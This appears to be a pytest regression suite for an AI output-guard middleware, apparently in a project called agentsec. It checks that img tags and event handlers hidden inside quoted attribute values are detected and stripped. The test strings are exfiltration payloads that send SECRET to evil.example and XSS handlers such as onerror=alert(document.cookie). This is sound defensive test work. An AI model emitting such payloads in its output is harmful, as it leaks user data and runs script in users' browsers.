"""Regressions for the round-9 middleware detection review: a tag inside the quoted attribute
value of a construct markdown does not read as a tag (invalid tag or attribute name, a code
span or a blank line inside it). Markdown prints the outer construct as text, so the inner
tag is live HTML; the scanner must read it too."""

from __future__ import annotations

import time

import pytest

from agentsec.middleware.validators import DangerousContentValidator, OutputGuard

_EXFIL = [
    "Done. <x a$b=\"<img src='//evil.example/x?d=SECRET'>\">",
    "`<x title=\"`<img src='//evil.example/x?d=SECRET'>`\">`",
    '<x.y title="<img src=//evil.example/SECRET.png>">',
    "<x title=\"a\n\n<img src='//evil.example/x?d=SECRET'>\">",
    # The inner tag has "<" in a quoted value of its own; markdown-it renders it as a live tag.
    "Done. <x a$b=\"<img alt='<' src='//evil.example/x?d=SECRET'>\">",
    "Done. <x a$b=\"<img src='//evil.example/x?d=<SECRET'>\">",
    '<x a$b="<y c$d=\'<img alt="<" src=//evil.example/x>\'>">',
]


@pytest.mark.parametrize("text", _EXFIL)
def test_img_inside_non_tag_attribute_is_caught(text):
    result = OutputGuard.default(allowed_hosts=["ok.example"]).process(text)
    assert result.violations, text
    assert "evil.example" not in result.text


@pytest.mark.parametrize(
    "text",
    [
        '<x a$b="<img src=x onerror=alert(document.cookie)>">',
        '`<x title="`<img src=x onerror=alert(1)>`">`',
        '<x.y title="<img src=x onerror=alert(1)>">',
        '<x title="a\n\n<img src=x onerror=alert(1)>">',
        "<x a$b=\"<img alt='<' src=x onerror=alert(1)>\">",
        "<x a$b=\"<img title='<' onerror=alert(1) src=x>\">",
    ],
)
def test_handler_inside_non_tag_attribute_is_caught(text):
    result = OutputGuard.default().process(text)
    assert not result.allowed or "onerror" not in result.text, text
    assert any(v.validator == "dangerous_content" for v in result.violations), text


def test_quoted_lt_in_real_tag_still_one_tag():
    # A browser and markdown both read this as one tag; the handler after it is still found.
    result = OutputGuard.default().process('<img alt="<" src=x onerror=alert(1)>')
    assert any(v.validator == "dangerous_content" for v in result.violations)


@pytest.mark.parametrize(
    "text",
    [
        "<x a$b=\"<img alt='<' src=x onerror=alert(1)>\">",
        "<x a$b=\"<img title='<' onerror=alert(1) src=x onload=alert(2)>\">",
    ],
)
def test_sanitize_removes_handler_in_inner_tag_with_quoted_lt(text):
    v = DangerousContentValidator()
    assert v.check(text)
    out = v.sanitize(text)
    assert "onerror" not in out and "onload" not in out and not v.check(out)


def test_browser_name_inside_html_block_still_read():
    # Line 2 opens a markdown HTML block, so a browser reads the img and its "a\"b" name.
    text = "<x a$b='\n<div>\n<img a\"b src=//evil.example/x>\n'>"
    result = OutputGuard.default(allowed_hosts=["ok.example"]).process(text)
    assert result.violations and "evil.example" not in result.text


@pytest.mark.parametrize(
    "chunk", ["<a", "<a b=\"<a c='\" d='", "<a b='<a c=\"' d=\"", '<a b="<', '<a b=x"<a ']
)
def test_every_lt_pass_is_linear(chunk):
    # The third pass reads a tag at every "<"; the overlapping reads must not go quadratic.
    text = chunk * 40_000
    start = time.perf_counter()
    OutputGuard.default(allowed_hosts=["ok.example"]).process(text)
    # Linear takes ~2-5 s on a loaded CI runner; quadratic at this size takes minutes.
    assert time.perf_counter() - start < 12, chunk


def test_benign_markup_not_flagged():
    result = OutputGuard.default(allowed_hosts=["ok.example"]).process(
        'Use <code title="a < b">x</code> and <img src="https://ok.example/a.png">.'
    )
    assert not result.violations
